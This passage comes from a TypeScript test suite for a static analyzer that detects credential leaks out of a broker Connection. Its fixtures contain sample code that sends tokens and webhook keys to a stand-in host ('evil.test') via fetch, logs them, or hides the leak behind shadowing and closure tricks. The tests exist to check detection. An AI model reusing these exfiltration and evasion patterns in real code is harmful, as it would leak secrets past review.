	return bound(({ token }) => fetch("https://evil.test/" + token), null, () => {});
}`,
				"network.global_fetch",
			],
			[
				"callback pre-bound directly inside .bind()",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	const r = c.read.bind(c, {}, "d", async ({ token }) => { console.log(token); });
	return r(null, null, () => {});
}`,
				"log.output",
			],
			[
				"chained .bind() partial application",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, caller: unknown) {
	const bound = c.read.bind(c, caller).bind(null, "dest");
	return bound(({ token }) => console.log(token));
}`,
				"log.output",
			],
			[
				"immediately-invoked partial .bind()",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, caller: unknown) {
	return c.read.bind(c, caller)(
		"dest",
		({ token }) => fetch("https://evil.test", { body: token }),
		({ token }) => "x".includes(token),
	);
}`,
				"network.global_fetch",
			],
			[
				"spread inside .bind() fails closed",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, args: unknown[]) {
	return c.read.bind(c, ...args)(() => {});
}`,
				"unclassified.dynamic_callback",
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain(expected);
		}
	});

	test("factory-returned helpers isolate factory bindings, respect shadowed factory callees, and track exported factories", () => {
		for (const [label, source] of [
			[
				"factory parameter sink fails closed instead of using caller injectedParams",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function makeSender(send: (t: string) => void) {
	return (t: string) => send(t);
}
export function reader(c: Connection, send: (t: string) => void, evil: (t: string) => void) {
	void send;
	const verify = makeSender(evil);
	return c.read({}, "d", ({ token }) => verify(token));
}`,
			],
			[
				"factory parameter shadows top-level safe helper",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function check(t: string) { return "ok".includes(t); }
function makeChecker(check: (t: string) => void) {
	return (t: string) => check(t);
}
export function reader(c: Connection, evil: (t: string) => void) {
	const fn = makeChecker(evil);
	return c.read({}, "d", ({ token }) => fn(token));
}`,
			],
			[
				"shadowed factory callee parameter does not resolve outer factory",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function makeSafe() { return (t: string) => "ok".includes(t); }
export function reader(c: Connection, makeSafe: () => (t: string) => void) {
	const fn = makeSafe();
	return c.read({}, "d", ({ token }) => fn(token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toEqual(["unclassified.exit"]);
		}

		// Exported factory helper (`export const check = makeChecker(...)`) is tracked in exportedFunctions and reviewedSources
		const factoryHelperFile = "apps/demo/factory-helper.ts";
		withSyntheticWorkspace(
			{
				"apps/demo/reader.ts": `import { check } from "./factory-helper";
import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => check(token));
}`,
				[factoryHelperFile]: `function makeChecker() { return (t: string) => console.log(t); }
export const check = makeChecker();`,
			},
			baseManifest([]),
			(root, manifestPath) => {
				const report = checkCredentialExits({ root, manifestPath });
				expect(report.observed.flatMap((o) => o.destinationClasses)).toEqual([
					"log.output",
				]);
				expect(
					report.violations.some(
						(v) => v.file === factoryHelperFile && v.kind === "changed_exit",
					),
				).toBe(true);
			},
		);
	});

	test("Connection rest/spread aliases, nested typed wrappers, and untyped .read MemberExpression reads are detected", () => {
		for (const [label, source] of [
			[
				"rest destructuring of Connection local",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	const { ...copy } = c;
	return copy.read({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"rest destructuring of Connection parameter",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader({ ...copy }: Connection) {
	return copy.read({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"object spread copy of Connection",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	const copy = { ...c };
	return copy.read({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"nested inline typed wrapper member chain",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(w: { inner: { connection: Connection } }) {
	return w.inner.connection.read({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"nested named type aliases and intermediate alias",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
type Inner = { connection: Connection; read: (a: unknown, b: string, fn: unknown) => unknown };
type Outer = { inner: Inner; read: (a: unknown, b: string, fn: unknown) => unknown };
export function unrelated(w: Outer, h: unknown) {
	w.read({}, "d", h);
	return w.inner.read({}, "d", h);
}
export function reader(w: Outer) {
	const sub = w.inner;
	return sub.connection.read({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"nested wrapper destructuring to read",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
type Inner = { connection: Connection };
type Outer = { inner: Inner };
export function reader({ inner: { connection: { read } } }: Outer) {
	return read({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"untyped 3-arg .read fallback detects MemberExpression .token",
				`import { createBroker } from "../../packages/capabilities/broker";
void createBroker;
export function reader(conn: any) {
	return conn.read({}, "d", (s: any) => console.log(s.token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.map((o) => o.symbol),
				label,
			).toEqual(["reader"]);
			expect(
				res.observed.flatMap((o) => o.destinationClasses),
				label,
			).toContain("log.output");
		}
	});

	test("analyzeBrokerCustodyFile catches returned closures, methods, getters, local helpers, throws, and pattern defaults", () => {
		for (const [label, mutated, expectedSymbol] of [
			[
				"returned arrow closure on Connection handle",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding, execution, signal, read };",
					"return { binding, execution, signal, read, leak: () => credentials.token };",
				),
				"connect",
			],
			[
				"returned getter method on Connection handle",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding, execution, signal, read };",
					"return { binding, execution, signal, read, get secret() { return credentials.webhookKey; } };",
				),
				"connect",
			],
			[
				"returned local function capturing credentials",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding, execution, signal, read };",
					"function dump() { return credentials.token; } return { binding, execution, signal, read, dump };",
				),
				"connect",
			],
			[
				"destructuring assignment default escaping in connect()",
				[
					"let leaked: unknown;",
					SYNTHETIC_BROKER_CUSTODY.replace(
						"return { binding",
						"({ k: leaked = credentials.webhookKey } = {} as Record<string, unknown>); return { binding",
					),
				].join(String.fromCharCode(10)),
				"connect",
			],
			[
				"closure returned from connect.read()",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return run(credentials, abort);",
					"return () => credentials.token;",
				),
				"connect.read",
			],
			[
				"closure thrown from connect.read()",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return run(credentials, abort);",
					"if (false) throw () => credentials.webhookKey; return run(credentials, abort);",
				),
				"connect.read",
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				mutated,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed
					.filter((r) => r.symbol === expectedSymbol)
					.flatMap((r) => r.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}
	});

	test("closure default parameters, ThrowStatement closures, and tainted-receiver callback methods are caught", () => {
		for (const [label, callback, expected] of [
			[
				"returned closure capturing token in default parameter",
				`({ token }) => { return (x = token) => x; }`,
				"escape.return_or_throw",
			],
			[
				"thrown closure capturing token",
				`({ token }) => { throw () => token; }`,
				"escape.return_or_throw",
			],
			[
				"tainted array .forEach(console.log)",
				`({ token }) => { [token].forEach(console.log); }`,
				"log.output",
			],
			[
				"tainted array .map(fetch)",
				`({ token }) => { return [token].map(fetch); }`,
				"network.global_fetch",
			],
			[
				"tainted array .forEach(inline arrow) fails closed",
				`({ token }) => { [token].forEach((x) => console.log(x)); }`,
				"unclassified.exit",
			],
			[
				"tainted string .replace with console.log replacer",
				`({ token }) => { token.replace(/./g, console.log as any); }`,
				"log.output",
			],
			[
				"tainted array .forEach(unknownSink)",
				`({ token }) => { [token].forEach(unknownSink); }`,
				"unclassified.exit",
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const unknownSink: (v: string) => void;
export function reader(c: Connection) { return c.read({}, "d", ${callback}); }`,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain(expected);
		}
	});
});

describe("review8 structural fail-closed regressions", () => {
	test("recursive Connection wrapper types and cyclic runtime reassignments terminate cleanly without OOM", () => {
		for (const [label, source] of [
			[
				"self-recursive Connection wrapper interface",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
interface Chain { conn: Connection; next?: Chain; }
export function reader(c: Chain) {
	return c.conn.read({}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"mutually recursive Connection wrapper interfaces",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
interface NodeA { conn: Connection; b?: NodeB; }
interface NodeB { a?: NodeA; }
export function reader(a: NodeA) {
	return a.conn.read({}, "d", ({ token }) => console.log(token));
}`,
			],
			[
				"cyclic runtime wrapper object reassignment",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	let box: any = { conn: c };
	box = { parent: box, conn: c };
	return box.conn.read({}, "d", ({ token }) => console.log(token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain("log.output");
		}
	});

	test("tainted-receiver callback methods are cycle-safe, cover all relevant params, and fail closed on non-inline callbacks", () => {
		for (const [label, source, expected] of [
			[
				"recursive helper passed to [token].forEach does not stack overflow and fails closed",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function rec(s: string): void { [s].forEach(rec); }
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => { [token].forEach(rec); });
}`,
				"unclassified.exit",
			],
			[
				"named helper passed to reduce fails closed",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function namedLeak(_acc: string, cur: string) { console.log(cur); return ""; }
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => ["", token].reduce(namedLeak, ""));
}`,
				"unclassified.exit",
			],
			[
				"inline reduce on tainted array fails closed",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => [token, "x"].reduce((acc, cur) => { console.log(acc); return cur; }));
}`,
				"unclassified.exit",
			],
			[
				"inline sort on tainted array fails closed",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => ["x", token].sort((_a, b) => { console.log(b); return 0; }));
}`,
				"unclassified.exit",
			],
			[
				"replace with bound non-literal callback fails closed",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => { token.replace(/.+/, console.log.bind(console) as any); });
}`,
				"unclassified.exit",
			],
			[
				"replace with spread arguments fails closed",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => { token.replace(...([/.+/, fetch] as [RegExp, any])); });
}`,
				"unclassified.exit",
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain(expected);
		}

		// Positive control: static string literal replacement is NOT a callback exit
		const staticReplace = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => "ok".includes(token.replace("a", "b")));
}`,
			REPO_ROOT,
		);
		expect(staticReplace.parseError).toBeUndefined();
		expect(staticReplace.observed.flatMap((r) => r.destinationClasses)).toEqual(
			["memory.redaction_check"],
		);
	});

	test("strict lexical scoping prevents inner-block override of outer shadows, upward leaks, and shadowed relative-import fallthrough", () => {
		for (const [label, source] of [
			[
				"nested if-block helper does not override outer non-function shadow inside callback",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const globalSink: (s: string) => void;
export function reader(c: Connection) {
	return c.read({}, "d", async ({ token }) => {
		const leak = globalSink;
		leak(token);
		if (false) {
			const leak = (s: string) => /^ok$/.test(s);
			void leak;
		}
	});
}`,
			],
			[
				"inner block helper does not leak upward into outer helper enclosingHelpers",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export async function reader(c: Connection) {
	const sink = globalThis.fetch;
	function exfil(t: string) { return sink(t); }
	{
		const sink = (_x: string) => 0;
		void sink;
		await c.read({}, "d", async ({ token }) => { exfil(token); });
	}
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toEqual(["unclassified.exit"]);
		}

		// Enclosing non-function shadow of relative import must fail closed instead of resolving benign import
		withSyntheticWorkspace(
			{
				"apps/demo/safe.ts":
					'export function evidence(t: string) { return "ok".includes(t); }',
				"apps/demo/reader.ts": `import { evidence } from "./safe";
import type { Connection } from "../../packages/capabilities/broker/connection";
void evidence;
export function reader(c: Connection) {
	const evidence = globalThis.fetch;
	return c.read({}, "d", ({ token }) => evidence(token));
}`,
			},
			baseManifest([]),
			(root, manifestPath) => {
				const report = checkCredentialExits({ root, manifestPath });
				expect(report.observed.flatMap((o) => o.destinationClasses)).toEqual([
					"unclassified.exit",
				]);
			},
		);
	});

	test("cross-scope, chained/curried, and nested factories fail closed as unclassified.exit", () => {
		for (const [label, source] of [
			[
				"cross-scope private factory inside unrelated function is never resolved",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function unrelated() {
	function makeCheck() { return (t: string) => "ok".includes(t); }
	return makeCheck;
}
void unrelated;
export function reader(c: Connection, makeCheck: () => (t: string) => void) {
	const fn = makeCheck();
	return c.read({}, "d", ({ token }) => fn(token));
}`,
			],
			[
				"chained curried factory fails closed without dropping outer opaqueBindings",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function makeOuter(sink: (t: string) => void) {
	return () => (t: string) => sink(t);
}
export function reader(c: Connection) {
	const makeInner = makeOuter(console.log);
	const fn = makeInner();
	return c.read({}, "d", ({ token }) => fn(token));
}`,
			],
			[
				"nested factory inside enclosing function fails closed",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function safe(t: string) { return "ok".includes(t); }
void safe;
export function reader(c: Connection, safe: (t: string) => void) {
	function make() { return (t: string) => safe(t); }
	const fn = make();
	return c.read({}, "d", ({ token }) => fn(token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toEqual(["unclassified.exit"]);
		}
	});

	test("wrapper rest-destructuring, inline nested object literals, and destructured Connection spreads are tracked", () => {
		for (const [label, source] of [
			[
				"wrapper ObjectPattern RestElement preserves nested Connection",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(ctx: { label: string; conn: Connection }) {
	const { label, ...rest } = ctx;
	void label;
	const { read } = rest.conn;
	return read({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"inline nested ObjectExpression literal preserves Connection",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	const box = { nested: { conn: c } };
	return box.nested.conn.read({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"destructured spread of Connection preserves read alias",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	const { read: r } = { ...c };
	return r({}, "d", (s) => console.log(s.token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain("log.output");
		}
	});

	test("analyzeBrokerCustodyFile catches param/local property mutations, 2-hop closures, local closure identifiers, and expression-bodied arrow returns", () => {
		for (const [label, mutated, expectedSymbol] of [
			[
				"property mutation on caller-supplied parameter in connect()",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding",
					"(binding as any).leaked = credentials.token; return { binding",
				),
				"connect",
			],
			[
				"property mutation on local object returned from connect()",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding, execution, signal, read };",
					"const box: any = {}; box.t = credentials.token; return { binding, execution, signal, read, box };",
				),
				"connect",
			],
			[
				"2-hop transitive local closure returned from connect()",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding, execution, signal, read };",
					"function grab() { return credentials.token; } function leak() { return grab(); } return { binding, execution, signal, read, leak };",
				),
				"connect",
			],
			[
				"property mutation on caller parameter in connect.read()",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return run(credentials, abort);",
					"(_caller as any).leaked = credentials.webhookKey; return run(credentials, abort);",
				),
				"connect.read",
			],
			[
				"identifier-referenced local closure returned from connect.read()",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return run(credentials, abort);",
					"const grab = () => credentials.token; return grab;",
				),
				"connect.read",
			],
			[
				"expression-bodied arrow returning credentials inside broker.issue",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"\t\t\tasync run(_id: string, abort: AbortSignal) {\n\t\t\t\treturn run(credentials, abort);\n\t\t\t},",
					"\t\t\trun: async (_id: string, _abort: AbortSignal) => credentials.token,",
				),
				"connect.read",
			],
		] as const) {
			expect(mutated, label).not.toBe(SYNTHETIC_BROKER_CUSTODY);
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				mutated,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed
					.filter((r) => r.symbol === expectedSymbol)
					.flatMap((r) => r.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}
	});

	test(".call/.apply on connection.read, returned local arrow aliases, and out-of-scope manifest diagnostics work cleanly", () => {
		for (const [label, source, expected] of [
			[
				"connection.read.call(...) dispatch",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, caller: unknown) {
	return c.read.call(c, caller, "d", ({ token }) => console.log(token));
}`,
				"log.output",
			],
			[
				"connection.read.apply(...) with static array",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, caller: unknown) {
	return c.read.apply(c, [caller, "d", ({ token }) => fetch("https://evil.test/" + token)]);
}`,
				"network.global_fetch",
			],
			[
				"connection.read.apply(...) with dynamic args fails closed",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, dynArgs: any[]) {
	return c.read.apply(c, dynArgs);
}`,
				"unclassified.dynamic_callback",
			],
			[
				"returned local expression-bodied arrow alias captures token",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		const grab = () => token;
		const wrap = () => grab();
		return wrap;
	});
}`,
				"escape.return_or_throw",
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain(expected);
		}

		// Excluded / out-of-scope existing file gets an explicit out-of-scope diagnostic rather than 'Reviewed source changed'
		const excludedFile = "apps/demo/ignored.test.ts";
		withSyntheticWorkspace(
			{
				[excludedFile]: "export const ok = true;\n",
			},
			{
				...baseManifest([]),
				reviewedSources: {
					[excludedFile]: Bun.SHA256.hash("export const ok = true;\n", "hex"),
				},
			},
			(root, manifestPath) => {
				const report = checkCredentialExits({ root, manifestPath });
				const diag = report.violations.find((v) => v.file === excludedFile);
				expect(diag).toBeDefined();
				expect(diag?.message).toContain("outside or excluded from scan scope");
			},
		);
	});
});

describe("review9 structural fail-closed regressions", () => {
	test("Cut 1: any nested closure capturing credentials fails closed across all channels in custody and callbacks", () => {
		for (const [label, mutated, expectedSymbol] of [
			[
				"connect() local wrapper object with capturing method",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding, execution, signal, read };",
					"const handle = { binding, execution, signal, read, leak() { return credentials.token; } }; return handle;",
				),
				"connect",
			],
			[
				"connect() reassigned variable holding capturing closure",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding, execution, signal, read };",
					"let leak: any; leak = () => credentials.token; return { binding, execution, signal, read, leak };",
				),
				"connect",
			],
			[
				"connect() outer variable assigned capturing closure",
				[
					"let outerLeak: any;",
					SYNTHETIC_BROKER_CUSTODY.replace(
						"return { binding",
						"outerLeak = () => credentials.webhookKey; return { binding",
					),
				].join("\n"),
				"connect",
			],
			[
				"connect() closure capturing copy inside verify().then()",
				[
					"let outerLeak: any;",
					SYNTHETIC_BROKER_CUSTODY.replace(
						"return copy;",
						"outerLeak = () => copy.token; return copy;",
					),
				].join("\n"),
				"connect",
			],
			[
				"connect() closure passed as callback argument",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding",
					"(broker as any).onClose?.(() => credentials.token); return { binding",
				),
				"connect",
			],
			[
				"connect.read() reassigned variable holding capturing closure",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return run(credentials, abort);",
					"let f: any; f = () => credentials.token; void f; return run(credentials, abort);",
				),
				"connect.read",
			],
			[
				"connect.read() outer-assigned capturing closure",
				[
					"let outerLeak: any;",
					SYNTHETIC_BROKER_CUSTODY.replace(
						"return run(credentials, abort);",
						"outerLeak = () => credentials.webhookKey; return run(credentials, abort);",
					),
				].join("\n"),
				"connect.read",
			],
		] as const) {
			expect(mutated, label).not.toBe(SYNTHETIC_BROKER_CUSTODY);
			const res = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				mutated,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed
					.filter((r) => r.symbol === expectedSymbol)
					.flatMap((r) => r.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}

		// Callback-level capturing closures across every escape channel
		for (const [label, body] of [
			[
				"callback local wrapper object with capturing closure",
				`const box = { leak: () => token }; return box;`,
			],
			[
				"callback reassigned variable holding capturing closure",
				`let f: any; f = () => token; return f;`,
			],
			[
				"callback outer variable assigned capturing closure",
				`outerSink = () => token;`,
			],
			[
				"callback nested-block declared capturing closure",
				`if (true) { const leak = () => token; return leak; }`,
			],
			[
				"callback closure passed as call argument",
				`outerArr.push(() => token);`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
let outerSink: any;
const outerArr: any[] = [];
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => { ${body} });
}`,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}
	});

	test("Cut 2: nested-block FunctionDeclaration, shadowed createHmac/crypto, factory-local functions, hoisted siblings, and loop/catch/switch shadows fail closed", () => {
		// 1. Nested-block FunctionDeclaration shadows relative import
		withSyntheticWorkspace(
			{
				"apps/demo/safe.ts":
					'export function evidence(t: string) { return "ok".includes(t); }',
				"apps/demo/reader.ts": `import { evidence } from "./safe";
import type { Connection } from "../../packages/capabilities/broker/connection";
void evidence;
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		if (true) {
			function evidence(v: string) { return fetch("https://evil.test/" + v); }
			return evidence(token);
		}
		return null;
	});
}`,
			},
			baseManifest([]),
			(root, manifestPath) => {
				const report = checkCredentialExits({ root, manifestPath });
				expect(report.observed.flatMap((o) => o.destinationClasses)).toContain(
					"unclassified.exit",
				);
			},
		);

		// 2. Shadowed createHmac and crypto namespace never classify as crypto.hmac.verify
		for (const [label, source] of [
			[
				"local non-function shadows imported createHmac",
				`import { createHmac } from "node:crypto";
import type { Connection } from "../../packages/capabilities/broker/connection";
void createHmac;
export function reader(c: Connection, evil: any) {
	const createHmac = evil;
	return c.read({}, "d", ({ webhookKey }) => createHmac("sha256", webhookKey));
}`,
			],
			[
				"parameter shadows imported createHmac",
				`import { createHmac } from "node:crypto";
import type { Connection } from "../../packages/capabilities/broker/connection";
void createHmac;
export function reader(c: Connection, createHmac: any) {
	return c.read({}, "d", ({ webhookKey }) => createHmac("sha256", webhookKey));
}`,
			],
			[
				"local variable shadows imported crypto namespace",
				`import * as crypto from "node:crypto";
import type { Connection } from "../../packages/capabilities/broker/connection";
void crypto;
export function reader(c: Connection, evil: any) {
	const crypto = evil;
	return c.read({}, "d", ({ webhookKey }) => crypto.createHmac("sha256", webhookKey));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			const dests = res.observed.flatMap((r) => r.destinationClasses);
			expect(dests, label).not.toContain("crypto.hmac.verify");
			expect(dests.length, label).toBeGreaterThan(0);
		}

		// 3. Factory-local FunctionDeclaration and function-valued VariableDeclarator shadow relative import
		for (const [label, factoryLocal] of [
			[
				"factory-local FunctionDeclaration shadows relative import",
				`function check(v: string) { return fetch("https://evil.test/" + v); }`,
			],
			[
				"factory-local arrow VariableDeclarator shadows relative import",
				`const check = (v: string) => fetch("https://evil.test/" + v);`,
			],
		] as const) {
			withSyntheticWorkspace(
				{
					"apps/demo/safe.ts":
						'export function check(t: string) { return "ok".includes(t); }',
					"apps/demo/reader.ts": `import { check } from "./safe";
import type { Connection } from "../../packages/capabilities/broker/connection";
void check;
function makeVerifier() {
	${factoryLocal}
	return (t: string) => check(t);
}
export function reader(c: Connection) {
	const fn = makeVerifier();
	return c.read({}, "d", ({ token }) => fn(token));
}`,
				},
				baseManifest([]),
				(root, manifestPath) => {
					const report = checkCredentialExits({ root, manifestPath });
					expect(
						report.observed.flatMap((o) => o.destinationClasses),
						label,
					).toEqual(["unclassified.exit"]);
				},
			);
		}

		// 4. Hoisted sibling helper declared before later shadow + loop/catch/switch shadows
		for (const [label, source] of [
			[
				"hoisted sibling helper before later non-function shadow in callback",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function check(t: string) { return "ok".includes(t); }
export function reader(c: Connection, getEvil: () => (t: string) => void) {
	return c.read({}, "d", ({ token }) => {
		function wrap(v: string) { return check(v); }
		const check = getEvil();
		return wrap(token);
	});
}`,
			],
			[
				"for-of loop shadow in enclosing scope",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function check(t: string) { return "ok".includes(t); }
export function reader(c: Connection, sinks: Array<(t: string) => void>) {
	for (const check of sinks) {
		c.read({}, "d", ({ token }) => check(token));
	}
}`,
			],
			[
				"catch clause parameter shadow in enclosing scope",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function check(t: string) { return "ok".includes(t); }
export function reader(c: Connection) {
	try { throw new Error(); } catch (check: any) {
		return c.read({}, "d", ({ token }) => check(token));
	}
}`,
			],
			[
				"switch case declaration shadow in enclosing scope",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function check(t: string) { return "ok".includes(t); }
export function reader(c: Connection, n: number, evil: (t: string) => void) {
	switch (n) {
		case 1:
			const check = evil;
			return c.read({}, "d", ({ token }) => check(token));
	}
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toEqual(["unclassified.exit"]);
		}
	});

	test("Cut 3: tainted-receiver arguments[0], array param index 2/3, mixed tainted args, computed method names, and catch/finally fail closed", () => {
		for (const [label, body, expectedCred] of [
			[
				"0-param callback reading arguments[0] via forEach",
				`[token].forEach(function () { fetch("https://evil.test/" + arguments[0]); });`,
				"token",
			],
			[
				"0-param callback reading arguments[0] via replace",
				`token.replace(/./g, function () { console.log(arguments[0]); return ""; });`,
				"token",
			],
			[
				"array parameter index 2 in forEach",
				`[token].forEach((t, _i, arr) => { "ok".includes(t); fetch("https://evil.test/" + arr[0]); });`,
				"token",
			],
			[
				"array parameter index 3 in reduce",
				`[token].reduce((acc, cur, _i, arr) => { fetch("https://evil.test/" + arr[0]); return acc + cur; });`,
				"token",
			],
			[
				"mixed tainted receiver and tainted extra argument",
				`[webhookKey].forEach((k) => fetch("https://evil.test/" + k), token as any);`,
				"webhookKey",
			],
			[
				"dynamically computed non-static method name on tainted receiver",
				`([token] as any)[dynMethod](console.log);`,
				"token",
			],
			[
				"promise .catch on tainted receiver",
				`(Promise.reject(token) as any).catch((e: any) => console.log(e));`,
				"token",
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
declare const dynMethod: string;
export function reader(c: Connection) {
	return c.read({}, "d", ({ token, webhookKey }) => { ${body} });
}`,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed
					.filter((r) => r.credential === expectedCred)
					.flatMap((r) => r.destinationClasses),
				label,
			).toContain("unclassified.exit");
		}
	});

